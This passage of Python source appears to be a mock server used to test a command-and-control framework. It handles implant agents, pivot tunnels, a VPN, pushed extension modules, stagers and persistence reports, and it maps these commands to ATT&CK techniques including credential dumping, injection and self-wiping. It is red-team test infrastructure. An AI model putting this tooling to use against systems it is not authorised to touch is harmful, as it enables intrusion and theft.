            # The topology takes the lock itself: it is a picture of
            # everything the manager knows.
            topology = self._pivot_topology()
            return ok({"tunnels": tunnels, "sessions": sessions, "topology": topology})

        if cmd == "transport.set":
            agent = str(args.get("agent", "") or "").strip()
            if not agent:
                return fail("transport.set: the agent is missing")
            with self._lock:
                known = agent in self.agents
            if not known:
                return fail(f"transport.set: unknown agent {agent!r}")
            primary = str(args.get("primary", "") or "").strip().lower()
            if not primary:
                return fail("transport.set: the primary transport is missing")
            if primary not in TRANSPORTS:
                return fail(
                    f"transport.set: {primary!r} is not a transport the framework knows"
                )
            fallback = []
            for name in args.get("fallback") or []:
                name = str(name).strip().lower()
                if name and name not in TRANSPORTS:
                    return fail(
                        f"transport.set: {name!r} is not a transport the framework knows"
                    )
                if name:
                    fallback.append(name)
            route = {
                "primary": primary,
                "fallback": fallback,
                "front": str(args.get("front", "") or "").strip(),
                "inspect": bool(args.get("inspect", False)),
                "http_path": str(args.get("http_path", "") or "").strip(),
                "ws_path": str(args.get("ws_path", "") or "").strip(),
            }
            with self._lock:
                self.routes[agent] = route
            self.emit("agent.route", agent, data={
                "primary": route["primary"],
                "fallback": ",".join(route["fallback"]),
                "front": route["front"],
                "inspect": route["inspect"],
            })
            out = dict(route)
            out["agent"] = agent
            return ok(out)

        if cmd == "transport.get":
            agent = str(args.get("agent", "") or "").strip()
            if not agent:
                return fail("transport.get: the agent is missing")
            with self._lock:
                route = self.routes.get(agent)
            if route is None:
                return fail(f"transport.get: the agent {agent!r} has no route")
            out = dict(route)
            out["agent"] = agent
            return ok(out)

        if cmd == "transport.list":
            with self._lock:
                routes = {
                    agent: dict(route) for agent, route in self.routes.items()
                }
            out = []
            for agent in sorted(routes):
                item = routes[agent]
                item["agent"] = agent
                out.append(item)
            return ok({"routes": out})

        # ---- the ledger of who asked --------------------------------------
        if cmd == "task.ledger-dig":
            with self._lock:
                entries = self.task_ledger
            digest = self._ledger_digest(entries)
            return ok({"entries": len(entries),
                       "first": entries[0]["seq"] if entries else 0,
                       "last": entries[-1]["seq"] if entries else 0,
                       "digest": digest})

        if cmd == "pivot.open":
            agent_id = str(args.get("id", ""))
            mode = str(args.get("mode", "socks")) or "socks"
            host = str(args.get("host", ""))
            port = int(args.get("port", 0) or 0)
            listen = str(args.get("listen", "")) or "127.0.0.1:0"
            dns = str(args.get("dns", "remote")) or "remote"
            claim = str(args.get("claim", "") or "")
            via = str(args.get("via", "") or "").strip()
            # The mock keeps the floor of a lease low (five seconds) so a
            # test can watch a door expire; the Go server keeps the real
            # floor of a minute.
            lease = int(args.get("lease", 0) or 0)
            if lease and (lease < 5 or lease > 86400):
                return fail("pivot.open: a lease is between five seconds and a day")
            through = str(args.get("through", "") or "")
            # The path of a chained pivot: the hops after the first agent.
            # The operator names the far end; the server walks the path.
            path = [str(x) for x in (args.get("path") or []) if str(x)]
            if path:
                through = path[0]
                # A chain names its way: the labels the operator wrote,
                # the agent ids when none were given.
                via = "-".join([agent_id] + path) if not via else via
            user = str(args.get("user", "") or "")
            password = str(args.get("password", "") or "")
            loopback = bool(args.get("loopback", False))
            with self._lock:
                known = agent_id in self.agents
            if not known:
                return fail(f"unknown agent {agent_id!r}")
            if dns not in ("remote", "local"):
                return fail(f"pivot.open: unknown dns mode {dns!r}")
            # A named pipe is the Windows equivalent of a Unix socket: it
            # lives in the file system of the host, so only a process on
            # the host can open it.  The mock has no named pipe of its
            # own, so it uses a socket of the file system, which has the
            # same shape.
            pipe = bool(args.get("pipe", False))
            pipe_name = str(args.get("pipe_name", "") or "")
            # The listener is bound before the agent is asked for a
            # session: the session is taken when the first connection
            # arrives, so a forward outlives the session it was opened
            # with.
            lhost, _, lport = listen.rpartition(":")
            lhost = lhost.strip("[]")
            if loopback:
                # The family of the listener is kept: an IPv6 listener
                # stays on the IPv6 loopback.
                lhost = "::1" if ":" in lhost else "127.0.0.1"
            if pipe:
                pipe_path = pipe_name or f"/tmp/umbra-pipe-{new_id('tun')}"
                listener = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
                try:
                    listener.bind(pipe_path)
                except OSError as exc:
                    listener.close()
                    return fail(f"pivot.open: the named pipe {pipe_path}: {exc}")
                listener.listen(16)
                address = f"pipe:{pipe_path}"
            else:
                family = socket.AF_INET6 if ":" in lhost else socket.AF_INET
                listener = socket.socket(family, socket.SOCK_STREAM)
                listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                try:
                    listener.bind((lhost or "127.0.0.1", int(lport or 0)))
                except OSError as exc:
                    listener.close()
                    return fail(f"pivot.open: listen {listen}: {exc}")
                listener.listen(16)
                bound = listener.getsockname()
                # An IPv6 address needs brackets, the way the Go server
                # renders it: "host:port" is not enough for "::1".
                if ":" in str(bound[0]):
                    address = f"[{bound[0]}]:{bound[1]}"
                else:
                    address = f"{bound[0]}:{bound[1]}"
            tunnel_id = new_id("tun")
            with self._lock:
                self.pivots[tunnel_id] = {
                    "stream": tunnel_id,
                    "agent_id": agent_id,
                    "mode": mode,
                    "listen": address,
                    "host": host,
                    "port": port,
                    "opened": _now(),
                    "last_active": _now(),
                    "streams": 0,
                    "bytes_up": 0,
                    "bytes_down": 0,
                    "state": "open",
                    "claim": claim,
                    "through": through,
                    "path": list(path),
                    "via": via,
                    "dns": dns,
                    "pipe": pipe,
                    "lease": lease,
                    "expires": (_now() + lease) if lease else 0.0,
                }
                if claim:
                    self.pivot_claims.setdefault(claim, []).append(tunnel_id)
            t = threading.Thread(
                target=self._pivot_accept,
                args=(listener, mode, host, port, tunnel_id, agent_id,
                      user, password, dns, list(self.pivot_deny), list(path)),
                daemon=True,
            )
            t.start()
            open_data: Dict[str, Any] = {"tunnel": tunnel_id,
                                         "listen": address,
                                         "claim": claim}
            if via:
                open_data["via"] = via
            if lease:
                open_data["lease"] = lease
                open_data["expires"] = _now() + lease
            self.emit("pivot.opened", agent_id, data=open_data)
            out: Dict[str, Any] = {
                "stream": tunnel_id,
                "agent_id": agent_id,
                "mode": mode,
                "listen": address,
                "host": host,
                "port": port,
                "claim": claim,
                "through": through,
                "path": list(path),
                "dns": dns,
                "pipe": pipe,
            }
            if via:
                out["via"] = via
            if lease:
                out["lease"] = lease
                out["expires"] = _now() + lease
            return ok(out)

        if cmd == "pivot.close":
            tunnel_id = str(args.get("stream", ""))
            with self._lock:
                info = self.pivots.pop(tunnel_id, None)
                if info is not None:
                    claim = str(info.get("claim", "") or "")
                    if claim and tunnel_id in self.pivot_claims.get(claim, []):
                        self.pivot_claims[claim] = [
                            t for t in self.pivot_claims[claim] if t != tunnel_id
                        ]
                        if not self.pivot_claims[claim]:
                            self.pivot_claims.pop(claim, None)
            if info is None:
                return fail(f"unknown tunnel {tunnel_id!r}")
            info["state"] = "closed"
            self.emit("pivot.closed", str(info.get("agent_id", "")), data={"tunnel": tunnel_id})
            return ok({"stream": tunnel_id, "closed": True})

        if cmd == "pivot.extend":
            # Push the closing of a leased door further out.  A door
            # without a lease has nothing to push.
            tunnel_id = str(args.get("stream", "") or "").strip()
            seconds = int(args.get("seconds", 0) or 0)
            if seconds < 5 or seconds > 86400:
                return fail("pivot.extend: a lease is between five seconds and a day")
            with self._lock:
                info = self.pivots.get(tunnel_id)
                if info is None:
                    return fail(f"unknown tunnel {tunnel_id!r}")
                if not info.get("expires"):
                    return fail("pivot.extend: the tunnel has no lease to extend")
                info["expires"] = _now() + seconds
                info["lease"] = seconds
                expires = info["expires"]
            self.emit("pivot.extended", str(info.get("agent_id", "")),
                      data={"tunnel": tunnel_id, "expires": int(expires)})
            return ok({"stream": tunnel_id, "lease": seconds,
                       "expires": expires})

        if cmd == "pivot.claim":
            with self._lock:
                claims = [
                    {"claim": name, "tunnels": list(ids)}
                    for name, ids in sorted(self.pivot_claims.items())
                ]
            return ok({"claims": claims, "count": len(claims)})

        if cmd == "pivot.release":
            claim = str(args.get("claim", "") or "").strip()
            if not claim:
                return fail("pivot.release: the release needs the name of a claim")
            with self._lock:
                ids = list(self.pivot_claims.pop(claim, []))
                for tunnel_id in ids:
                    info = self.pivots.pop(tunnel_id, None)
                    if info is not None:
                        info["state"] = "closed"
            for tunnel_id in ids:
                self.emit("pivot.closed", "", data={"tunnel": tunnel_id,
                                                    "claim": claim})
            return ok({"claim": claim, "closed": ids, "count": len(ids)})

        # ---- layer-3 tunnel ----------------------------------------------
        if cmd == "vpn.status":
            status = self.vpn.status()
            status["listen"] = self.vpn.address()
            peers = self.vpn.peers()
            status["bytes_in"] = sum(int(p.get("bytes_in", 0)) for p in peers)
            status["bytes_out"] = sum(int(p.get("bytes_out", 0)) for p in peers)
            return ok(status)

        if cmd == "vpn.peers":
            peers = self.vpn.peers()
            return ok({"peers": peers, "count": len(peers)})

        if cmd == "vpn.routes":
            routes = self.vpn.routes()
            return ok({
                "routes": [
                    {
                        "peer": r["peer"],
                        "network": r["network"],
                        "bytes": r["bytes"],
                        "packets": r["packets"],
                    }
                    for r in routes
                ],
                "count": len(routes),
            })

        if cmd == "vpn.route":
            peer = str(args.get("peer", ""))
            network = str(args.get("network", ""))
            if not peer or not network:
                return fail("vpn.route needs a peer and a network")
            if bool(args.get("remove", False)):
                if not self.vpn.remove_route(network):
                    return fail(f"vpn.route: no route for {network!r}")
                return ok({"removed": True, "network": network})
            try:
                route = self.vpn.set_route(peer, network)
            except KeyError:
                return fail(f"vpn.route: unknown peer {peer!r}")
            except ValueError as exc:
                return fail(f"vpn.route: {exc}")
            return ok({
                "peer": route["peer"],
                "network": route["network"],
                "bytes": route["bytes"],
                "packets": route["packets"],
            })

        if cmd == "vpn.ping":
            peer = str(args.get("peer", ""))
            if not peer:
                return fail("vpn.ping needs a peer")
            timeout = 5.0
            try:
                timeout = max(0.1, int(args.get("timeout_ms", 5000)) / 1000.0)
            except (TypeError, ValueError):
                pass
            try:
                rtt = self.vpn.ping(peer, timeout=timeout)
            except KeyError:
                return fail(f"vpn.ping: unknown peer {peer!r}")
            except TimeoutError:
                return fail("vpn.ping: the peer did not answer")
            return ok({
                "peer": peer,
                "rtt_ms": int(rtt * 1000),
                "rtt_text": f"{rtt * 1000:.3f}ms",
            })

        if cmd == "vpn.allocate":
            agent_id = str(args.get("id", ""))
            with self._lock:
                known = agent_id in self.agents
            if not known:
                return fail(f"unknown agent {agent_id!r}")
            address = self.vpn.allocate(agent_id)
            return ok({"id": agent_id, "address": address})

        # ---- extension store ----------------------------------------------
        if cmd == "armory.list":
            with self._lock:
                installed = [dict(e) for e in self.armory.values()]
            return ok({
                "entries": [_module_view(e) for e in installed],
                "installed": [
                    {
                        "name": e["name"],
                        "version": e.get("version", ""),
                        "sha256": e["sha256"],
                        "size": e["size"],
                        "installed": _now(),
                        "caps": list(e.get("caps") or []),
                        "format": e.get("format", ""),
                    }
                    for e in installed
                ],
                "verified": True,
            })

        if cmd == "armory.search":
            query = str(args.get("query", "")).strip().lower()
            with self._lock:
                entries = [dict(e) for e in self.armory.values()]
            found = [e for e in entries if not query or _module_matches(e, query)]
            found.sort(key=lambda e: e["name"])
            return ok({
                "entries": [_module_view(e) for e in found],
                "count": len(found),
                "query": query,
            })

        if cmd == "armory.needs":
            name = str(args.get("name", ""))
            if not name:
                return fail("armory.needs needs a name")
            with self._lock:
                entry = self.armory.get(name)
            if entry is None:
                return fail(f"unknown extension {name!r}")
            missing = [dep for dep in entry.get("requires", [])
                       if dep not in self.armory]
            return ok({
                "name": entry["name"],
                "version": entry.get("version", ""),
                "format": entry.get("format", ""),
                "os": entry.get("os", "windows"),
                "arch": entry.get("arch", "amd64"),
                "digest": entry.get("sha256", ""),
                "caps": list(entry.get("caps") or []),
                "args": list(entry.get("args") or []),
                "output": dict(entry.get("output") or {}),
                "requires": list(entry.get("requires") or []),
                "missing": missing,
            })

        if cmd == "armory.versions":
            name = str(args.get("name", ""))
            if not name:
                return fail("armory.versions needs a name")
            with self._lock:
                versions = sorted(
                    [e.get("version", "") for e in self.armory.values()
                     if e["name"] == name],
                    reverse=True,
                )
            return ok({"name": name, "versions": versions, "count": len(versions)})

        if cmd == "armory.resolve":
            name = str(args.get("name", ""))
            if not name:
                return fail("armory.resolve needs a name")
            with self._lock:
                entry = self.armory.get(name)
            if entry is None:
                return fail(f"unknown extension {name!r}")
            order = []
            seen = set()

            def visit(current: str) -> None:
                if current in seen:
                    return
                seen.add(current)
                with self._lock:
                    dep = self.armory.get(current)
                if dep is None:
                    return
                for required in dep.get("requires", []):
                    visit(required)
                order.append(current)

            visit(name)
            return ok({
                "name": name,
                "order": order,
                "count": len(order),
                "modules": [_module_view(self.armory[n]) for n in order
                            if n in self.armory],
                "resolved": True,
            })

        if cmd == "armory.import":
            url = str(args.get("url", ""))
            if not url:
                return fail("armory.import needs an url")
            # The test double has no mirror to talk to.  It answers with the
            # catalogue it already holds, so the console path is exercised
            # end to end; the real server fetches the catalogue over https
            # and verifies every signature before it merges it.
            with self._lock:
                count = len(self.armory)
            return ok({
                "source": url,
                "entries": count,
                "url": url,
                "verified": True,
            })

        if cmd == "armory.install":
            name = str(args.get("name", ""))
            if not name:
                return fail("armory.install needs a name")
            with self._lock:
                entry = self.armory.get(name)
            if entry is None:
                return fail(f"unknown extension {name!r}")
            return ok({
                "name": entry["name"],
                "version": entry.get("version", ""),
                "sha256": entry["sha256"],
                "size": entry["size"],
                "installed": _now(),
            })

        if cmd == "armory.remove":
            name = str(args.get("name", ""))
            with self._lock:
                entry = self.armory.pop(name, None)
            if entry is None:
                return fail(f"unknown extension {name!r}")
            return ok({"name": name, "removed": True})

        if cmd == "armory.run":
            name = str(args.get("name", ""))
            agent_id = str(args.get("id", ""))
            with self._lock:
                entry = self.armory.get(name)
                known = agent_id in self.agents
            if entry is None:
                return fail(f"unknown extension {name!r}")
            if not known:
                return fail(f"unknown agent {agent_id!r}")
            # The capability negotiation: a module that needs something the
            # host cannot do is never pushed to it.  The agent says what it
            # can do in its handshake; an agent that says nothing is allowed
            # everything, because it predates the list.
            caps = self.agent_caps(agent_id)
            missing = [c for c in entry.get("caps", []) if c not in caps]
            if missing:
                return fail(
                    f"the agent {agent_id} cannot run {name}: it lacks "
                    f"{', '.join(missing)}"
                )
            task = {
                "id": new_id("t"),
                "agent_id": agent_id,
                "kind": "ext",
                "args": {
                    "name": name,
                    "data": entry["data"],
                    "args": args.get("args") or {},
                    "manifest": _module_manifest(entry),
                },
                "state": "queued",
                "code": 0,
                "out": b"",
                "err": "",
                "created": _now(),
            }
            with self._lock:
                self.tasks[task["id"]] = task
            return ok({"task_id": task["id"], "agent_id": agent_id, "name": name})

        # ---- command namespace ---------------------------------------------
        if cmd == "alias.list":
            with self._lock:
                aliases = [dict(a) for a in self.aliases.values()]
            return ok({"aliases": aliases, "count": len(aliases)})

        if cmd == "alias.add":
            # The command namespace is shared: the team writes the aliases
            # everybody uses, and everybody sees who wrote them.
            name = str(args.get("name", "")).strip()
            if not name:
                return fail("alias.add needs a name")
            kind = str(args.get("kind", "") or "")
            extension = str(args.get("extension", "") or "")
            if not kind and not extension:
                return fail("alias.add needs a kind or an extension")
            entry = {
                "name": name,
                "kind": kind,
                "extension": extension,
                "args": args.get("args") or {},
                "args_spec": list(args.get("args_spec") or []),
                "description": str(args.get("description", "") or ""),
                "by": operator,
                "created": _now(),
            }
            with self._lock:
                self.aliases[name] = entry
            self.emit("alias.created", data={"name": name, "kind": kind})
            return ok({"name": name, "kind": kind, "by": operator, "created": True})

        if cmd == "alias.remove":
            name = str(args.get("name", ""))
            with self._lock:
                if name not in self.aliases:
                    return fail(f"alias.remove: unknown alias {name!r}")
                del self.aliases[name]
            self.emit("alias.removed", data={"name": name})
            return ok({"name": name, "removed": True})

        if cmd == "alias.run":
            name = str(args.get("name", ""))
            agent_id = str(args.get("id", ""))
            with self._lock:
                entry = self.aliases.get(name)
                known = agent_id in self.agents
            if entry is None:
                return fail(f"unknown alias {name!r}")
            if not known:
                return fail(f"unknown agent {agent_id!r}")
            task_args = {**entry.get("args", {}), **(args.get("args") or {})}
            # An alias that names an extension expands into the module
            # task, and the manifest of that module travels with it: the
            # target refuses a module it cannot read.
            extension = str(entry.get("extension", "") or "")
            if extension:
                with self._lock:
                    module = self.armory.get(extension)
                if module is None:
                    return fail(f"unknown extension {extension!r}")
                task_args = {
                    "name": extension,
                    "data": module["data"],
                    "args": task_args,
                    "manifest": _module_manifest(module),
                }
            task = {
                "id": new_id("t"),
                "agent_id": agent_id,
                "kind": entry["kind"],
                "args": task_args,
                "state": "queued",
                "code": 0,
                "out": b"",
                "err": "",
                "created": _now(),
            }
            with self._lock:
                self.tasks[task["id"]] = task
            return ok({"task_id": task["id"], "agent_id": agent_id, "name": name})

        # ---- team ------------------------------------------------------------
        if cmd == "team.sync":
            with self._lock:
                agents = [dict(a) for a in self.agents.values()]
                operators = [dict(o) for o in self.op_sessions.values()]
                chat = [dict(m) for m in self.chat[-50:]]
            return ok({
                "server_time": _now(),
                "version": "mock",
                "agents": agents,
                "operators": operators,
                "chat": chat,
            })

        if cmd == "team.handover":
            # The handover: everything a colleague needs to take the
            # engagement over.  The server knows the engagement; the
            # console adds its own notes to the document it renders.
            now = time.time()
            with self._lock:
                agents = [dict(a) for a in self.agents.values()]
                open_tasks = [dict(t) for t in self.tasks.values()
                              if t.get("state") in ("queued", "delivered")]
                findings = [dict(t) for t in self.tasks.values()
                            if t.get("kind") == "recon"]
                sessions = [dict(s) for s in self.open_sessions.values()]
                artifacts = [dict(a) for a in self.artifacts.values()]
                operators = []
                for name, live in sorted(self.op_sessions.items()):
                    idle = int(max(0.0, now - live.get("last_seen", now)))
                    operators.append({
                        "name": name,
                        "role": live.get("role", ""),
                        "focus": live.get("focus", ""),
                        "idle_sec": idle,
                        "stale": idle >= CLAIM_LEASE,
                    })
                persistence = []
                for agent in self.agents.values():
                    for entry in agent.get("persist", []) or []:
                        persistence.append({
                            "agent_id": agent.get("id", ""),
                            "technique": entry.get("technique", ""),
                            "name": entry.get("name", ""),
                            "location": entry.get("location", ""),
                            "state": entry.get("state", ""),
                        })
            finding_rows = []
            for task in findings:
                row = {
                    "task_id": task.get("id", ""),
                    "agent_id": task.get("agent_id", ""),
                    "at": task.get("created", 0),
                }
                meta = task.get("meta") or {}
                if "recon_total" in meta:
                    row["total"] = meta["recon_total"]
                out = task.get("out") or b""
                if isinstance(out, (bytes, bytearray)):
                    out = bytes(out)
                if out:
                    row["excerpt"] = out[:400].decode("utf-8", "replace")
                finding_rows.append(row)
            task_rows = []
            for task in open_tasks:
                row = {
                    "id": task.get("id", ""),
                    "agent_id": task.get("agent_id", ""),
                    "kind": task.get("kind", ""),
                    "state": task.get("state", ""),
                    "created": task.get("created", 0),
                }
                if task.get("claimed_by"):
                    row["claimed_by"] = task["claimed_by"]
                if task.get("assigned_to"):
                    row["assigned_to"] = task["assigned_to"]
                task_rows.append(row)
            return ok({
                "generated": _now(),
                "by": operator,
                "agents": agents,
                "tasks": task_rows,
                "findings": finding_rows,
                "persistence": persistence,
                "sessions": sessions,
                "artifacts": artifacts,
                "operators": operators,
                "events": [dict(e) for e in self.events[-25:]],
            })

        # ---- stagers ----------------------------------------------------------
        if cmd == "stager.generate":
            platform = str(args.get("platform", "windows"))
            transport = str(args.get("transport", "tcp"))
            server = str(args.get("server", "")) or "127.0.0.1:4001"
            url = str(args.get("url", ""))
            digest = str(args.get("sha256", ""))
            agent_id = str(args.get("agent_id", ""))
            mode = str(args.get("mode", "download"))
            store_name = str(args.get("store", ""))
            # Like the Go server, an empty store_base means the
            # server's own HTTP listener serves the store.
            store_base = str(args.get("store_base", "") or "") or f"127.0.0.1:{self.port}"
            script = _render_stager(
                platform=platform,
                transport=transport,
                server=server,
                url=url,
                digest=digest,
                agent_id=agent_id,
                mode=mode,
                store_name=store_name,
                store_base=store_base,
                args=args,
            )
            if script is None:
                return fail("stager.generate: the stager cannot be rendered")
            return ok({
                "platform": platform,
                "transport": transport,
                "server": server,
                "mode": mode,
                "stager": script,
            })

        return fail(f"unknown command {cmd!r}")

    # -- events ----------------------------------------------------------
    def _fire_alerts(self, ev: Dict[str, Any]) -> None:
        """The alert rules, mirrored from the Go hub's checkAlerts.

        A matching rule posts its alert to the rule's webhook (when it
        sets one) and announces an 'alert' event of its own.  The
        cooldown is kept per rule name; an alert never triggers one.
        """
        if ev.get("kind") == "alert":
            return
        agent_id = str(ev.get("agent_id", "") or "")
        data = ev.get("data") or {}
        for rule in list(self.alerts):
            if not isinstance(rule, dict):
                continue
            if str(rule.get("event", "") or "") not in ("", ev.get("kind")):
                continue
            prefix = str(rule.get("agent", "") or "")
            if prefix and not agent_id.startswith(prefix):
                continue
            if str(rule.get("task_kind", "") or "") not in ("", str(data.get("kind", ""))):
                continue
            tag = str(rule.get("tag", "") or "")
            if tag and tag not in ((self.agents.get(agent_id) or {}).get("tags") or []):
                continue
            name = str(rule.get("name", "") or "")
            cooldown = float(rule.get("cooldown_s", 0) or 0)
            now = _now()
            with self._lock:
                if cooldown > 0 and now - self._alert_fired.get(name, 0) < cooldown:
                    continue
                self._alert_fired[name] = now
            url = str(rule.get("webhook", "") or "").strip()
            if url:
                payload = {"rule": name, "event": ev.get("kind"),
                           "agent_id": agent_id, "task_id": ev.get("task_id", ""),
                           "data": data, "time": now}

                def _post(u: str = url, p: Dict[str, Any] = payload) -> None:
                    try:
                        req = urllib.request.Request(
                            u, data=json.dumps(p).encode(),
                            headers={"Content-Type": "application/json"})
                        with urllib.request.urlopen(req, timeout=5) as resp:
                            resp.read()
                    except Exception:
                        pass

                threading.Thread(target=_post, daemon=True).start()
            self.emit("alert", agent_id, task_id=str(ev.get("task_id", "")),
                      data={"rule": name, "event": ev.get("kind"), "detail": data})

    def emit(
        self,
        kind: str,
        agent_id: str = "",
        *,
        task_id: str = "",
        data: Optional[Dict[str, Any]] = None,
        to: str = "",
        sender: str = "",
    ) -> None:
        """Publish an event; `to` addresses it to one console (empty = team)."""
        ev = {"kind": kind, "at": _now(), "agent_id": agent_id, "task_id": task_id, "data": data or {}}
        if sender:
            ev["from"] = sender
        if to:
            ev["to"] = to
        with self._lock:
            self._event_seq += 1
            ev["seq"] = self._event_seq
            self.events.append(ev)
            if len(self.events) > 2000:
                del self.events[:len(self.events) - 2000]
            subs = list(self.subscribers)
        for name, q in subs:
            if to and name not in (to, sender):
                continue
            try:
                q.put_nowait(ev)
            except queue.Full:
                pass
        self._fire_alerts(ev)
        # The wires of the outside world are served last, after the
        # consoles, and never under the lock: a slow receiver keeps
        # nothing waiting.
        self._dispatch_hooks(ev)

    # -- the wires to the outside world --------------------------------
    # The mock answers the hook commands the way the real server does:
    # a wire is an address, a list of the kinds it carries (a name
    # ending in a star matches a beginning) and a secret that signs
    # every post.  The posts really go out: the tests stand at the
    # other end and check what the server told the world.

    @staticmethod
    def _carries(patterns: List[str], kind: str) -> bool:
        """Whether one wire carries the kind of this event."""
        if not patterns:
            return True
        for pattern in patterns:
            if pattern == kind:
                return True
            if pattern.endswith("*") and kind.startswith(pattern[:-1]):
                return True
        return False

    def _dispatch_hooks(self, ev: Dict[str, Any]) -> None:
        """Post one event down every wire that carries its kind."""
        with self._lock:
            wires = [dict(h) for h in self.hooks.values()
                     if self._carries(list(h.get("kinds") or []),
                                      str(ev.get("kind", "")))]
        for hook in wires:
            thread = threading.Thread(
                target=self._post_hook,
                args=(hook, ev),
                daemon=True,
            )
            thread.start()

    def _post_hook(self, hook: Dict[str, Any], ev: Dict[str, Any]) -> Dict[str, Any]:
        """Post one event down one wire and write the delivery down.

        The body is the event the console would have seen, numbered and
        timed the same way.  When the wire has a secret, the body is
        signed with HMAC-SHA256 in hex after the word ``sha256=``, the
        way the receivers of the world expect it.
        """
        body = json.dumps({
            "seq": ev.get("seq", 0),
            "kind": ev.get("kind", ""),
            "agent_id": ev.get("agent_id", ""),
            "task_id": ev.get("task_id", ""),
            "at": ev.get("at", ""),
            "data": ev.get("data") or {},
            "test": bool(ev.get("test", False)),
        }).encode("utf-8")
        headers = {
            "Content-Type": "application/json",
            "User-Agent": "umbra-hook/1",
            "X-Umbra-Event": str(ev.get("kind", "")),
        }
        secret = str(hook.get("secret", "") or "")
        if secret:
            digest = hmac.new(secret.encode("utf-8"), body,
                              hashlib.sha256).hexdigest()
            headers["X-Umbra-Signature"] = f"sha256={digest}"
        delivery = {
            "hook_id": hook.get("id", ""),
            "kind": ev.get("kind", ""),
            "seq": ev.get("seq", 0),
            "when": time.time(),
            "status": 0,
            "latency_ms": 0,
            "err": "",
        }
        started = time.monotonic()
        try:
            req = urllib.request.Request(hook["url"], data=body,
                                         headers=headers, method="POST")
            with urllib.request.urlopen(req, timeout=4) as resp:
                delivery["status"] = resp.status
                resp.read(4096)
        except urllib.error.HTTPError as exc:
            delivery["status"] = exc.code
        except Exception as exc:  # noqa: BLE001 - the wire is the outside world
            delivery["err"] = str(exc)
        delivery["latency_ms"] = int((time.monotonic() - started) * 1000)
        with self._lock:
            self.hook_deliveries.append(delivery)
            if len(self.hook_deliveries) > 256:
                del self.hook_deliveries[:len(self.hook_deliveries) - 256]
        return delivery


def _string_list(value: Any) -> List[str]:
    """Read a list of strings; a comma separated string counts as one."""
    if value is None:
        return []
    if isinstance(value, str):
        return [part.strip() for part in value.split(",") if part.strip()]
    if isinstance(value, (list, tuple)):
        out = []
        for item in value:
            if isinstance(item, str) and item.strip():
                out.append(item.strip())
        return out
    return []


def _filter_of(args: Dict[str, Any]) -> Dict[str, Any]:
    """The filter of an RPC: a nested map or the flat arguments."""
    raw = args.get("filter")
    keys = ("state", "transport", "os", "arch", "tag", "user", "persisted")
    if isinstance(raw, dict):
        merged = dict(raw)
        for key in keys:
            if key not in merged and key in args:
                merged[key] = args[key]
        return merged
    return {key: args[key] for key in keys if key in args}


def _agent_matches(agent: Dict[str, Any], args: Dict[str, Any]) -> bool:
    """Does the agent match the filter of the call?"""
    filt = _filter_of(args)
    for key in ("state", "transport", "os", "arch", "user"):
        want = filt.get(key)
        if want in (None, ""):
            continue
        if str(agent.get(key, "")).lower() != str(want).lower():
            return False
    tag = filt.get("tag")
    if tag:
        tags = [str(t).lower() for t in agent.get("tags", [])]
        if str(tag).lower() not in tags:
            return False
    persisted = filt.get("persisted")
    if persisted not in (None, ""):
        covered = len(agent.get("persist") or []) > 0
        want = str(persisted).lower()
        if want in ("1", "yes", "true") and not covered:
            return False
        if want in ("0", "no", "false") and covered:
            return False
    return True


def _has_targets(args: Dict[str, Any]) -> bool:
    """Did the call name any target at all?"""
    if _string_list(args.get("agents")) or _string_list(args.get("ids")):
        return True
    return bool(_filter_of(args))


def _rechain_audit(entries: List[Dict[str, Any]]) -> None:
    """Link the entries of the trail again from the empty head."""
    head = ""
    for entry in entries:
        entry["hash"] = _audit_chain_hash(head, entry)
        head = str(entry["hash"])


def _audit_chain_hash(head: str, entry: Dict[str, Any]) -> str:
    """The link of a ledger entry to the one before it.

    The hash covers the bytes of the entry and the hash of the entry
    before it, so a line that was edited, removed or added after the
    fact breaks every link after it.
    """
    body = {key: value for key, value in entry.items() if key != "hash"}
    raw = json.dumps(body, sort_keys=True, separators=(",", ":")).encode()
    return hashlib.sha256(head.encode() + b"|" + raw).hexdigest()


# The kinds of indicator the hunt understands.  The Go server keeps the
# same list in server/internal/hunt, and the implants know how to look
# for each of them on their own platform.
HUNT_KINDS = ("hash", "path", "mutex", "registry", "certificate",
              "process", "service")

# The wall of the techniques the team uses (attack.coverage).  The
# table mirrors server/internal/attack/attack.go row for row: the mock
# answers the way the real server answers, so a test that counts the
# wall here counts the same wall there.
ATTACK_TABLE: List[Tuple[str, str, str, Tuple[str, ...]]] = [
    ("T1595", "Active Scanning", "reconnaissance",
     ("recon", "recon.suggest", "scan")),
    ("T1082", "System Information Discovery", "discovery",
     ("sysinfo", "env", "triage", "pwd")),
    ("T1057", "Process Discovery", "discovery", ("ps",)),
    ("T1083", "File and Directory Discovery", "discovery",
     ("ls", "dir", "find")),
    ("T1016", "System Network Configuration Discovery", "discovery",
     ("netinfo", "wifi.profiles", "wifi.dump", "resolve")),
    ("T1018", "Remote System Discovery", "discovery", ("domain.map",)),
    ("T1046", "Network Service Discovery", "discovery", ("scan",)),
    ("T1518.001", "Software Discovery: Security Software", "discovery",
     ("av.survey", "evade.posture")),
    ("T1120", "Peripheral Device Discovery", "discovery",
     ("usb.history", "bluetooth.scan")),
    ("T1059", "Command and Scripting Interpreter", "execution",
     ("shell", "cmd", "script")),
    ("T1106", "Native API", "execution", ("bof", "coff", "ext", "wasm")),
    ("T1516", "Input Injection", "execution",
     ("ui.tap", "ui.text", "ui.scroll", "ui.global", "ui.events",
      "ui.stream")),
    ("T1547", "Boot or Logon Autostart Execution", "persistence",
     ("persist", "persist.list", "persist.verify", "persist.migrate",
      "persist.health", "unpersist")),
    ("T1068", "Exploitation for Privilege Escalation",
     "privilege-escalation", ("privesc",)),
    ("T1134", "Access Token Manipulation", "privilege-escalation",
     ("token",)),
    ("T1055", "Process Injection", "defense-evasion", ("inject",)),
    ("T1620", "Reflective Code Loading", "defense-evasion",
     ("shellcode", "coff", "bof")),
    ("T1497", "Virtualization/Sandbox Evasion", "defense-evasion",
     ("emulator.detect",)),
    ("T1027", "Obfuscation", "defense-evasion",
     ("evade.profile", "evade.shape", "hygiene.memory",
      "hygiene.process")),
    ("T1562", "Impair Defenses", "defense-evasion",
     ("evade.killswitch", "evade.suicide")),
    ("T1070.004", "Indicator Removal: File Deletion", "defense-evasion",
     ("anti.forensic", "wipe.survey", "wipe.run", "wipe.verify",
      "wipe.self")),
    ("T1070.006", "Indicator Removal: Timestomp", "defense-evasion",
     ("touch",)),
    ("T1003", "OS Credential Dumping", "credential-access", ("creds",)),
    ("T1552", "Unsecured Credentials", "credential-access",
     ("wifi.profiles",)),
